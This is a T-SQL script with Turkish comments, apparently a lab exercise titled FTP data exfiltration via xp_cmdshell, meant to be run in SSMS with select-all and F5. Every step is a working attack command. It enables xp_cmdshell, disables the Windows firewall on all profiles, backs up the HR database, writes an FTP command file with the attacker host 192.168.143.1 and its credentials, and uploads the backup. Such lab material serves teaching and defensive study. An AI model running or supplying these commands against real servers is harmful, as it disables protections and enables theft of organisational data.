/* ============================================================
   4.7  FTP ILE VERI SIZDIRMA  (xp_cmdshell uzerinden)
   Senaryo: Saldirgan, ele gecirdigi sunucudan bir veritabani
   yedegini FTP ile DISARIDAKI kendi makinesine (host) gonderir.
   FTP sunucu (host): 192.168.143.1   kullanici: hacker  sifre: Parola123!
   SSMS'te Windows Authentication ile ac, tamamini sec, F5.
   ============================================================ */
USE master;
GO

-- 0) xp_cmdshell acik olsun (B4'te acmistik; garanti icin tekrar)
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
GO

-- 1) Saldirgan once savunmayi kapatir: VM guvenlik duvari OFF
--    (aktif-mod FTP veri kanalinin geri baglanabilmesi icin de gerekli)
EXEC xp_cmdshell 'netsh advfirewall set allprofiles state off';
GO

-- 2) Calisma klasoru
EXEC xp_cmdshell 'if not exist C:\temp mkdir C:\temp';
GO

-- 3) Sizdirilacak veri: HR veritabaninin yedegini al (.bak)
BACKUP DATABASE HR TO DISK = 'C:\temp\HR.bak' WITH INIT, COMPRESSION;
GO

-- 4) FTP komut dosyasini (ftpcmd.txt) olustur  (her satir ayri echo)
EXEC xp_cmdshell 'echo open 192.168.143.1> C:\temp\ftpcmd.txt';
EXEC xp_cmdshell 'echo hacker>> C:\temp\ftpcmd.txt';
EXEC xp_cmdshell 'echo Parola123!>> C:\temp\ftpcmd.txt';
EXEC xp_cmdshell 'echo binary>> C:\temp\ftpcmd.txt';
EXEC xp_cmdshell 'echo put C:\temp\HR.bak HR.bak>> C:\temp\ftpcmd.txt';
EXEC xp_cmdshell 'echo quit>> C:\temp\ftpcmd.txt';
GO

-- 5) FTP ile gonder  (ftp.exe, olusturulan script dosyasiyla)
EXEC xp_cmdshell 'ftp -s:C:\temp\ftpcmd.txt';
GO

-- 6) (Opsiyonel) Olusan ftpcmd.txt icerigini goster
EXEC xp_cmdshell 'type C:\temp\ftpcmd.txt';
GO
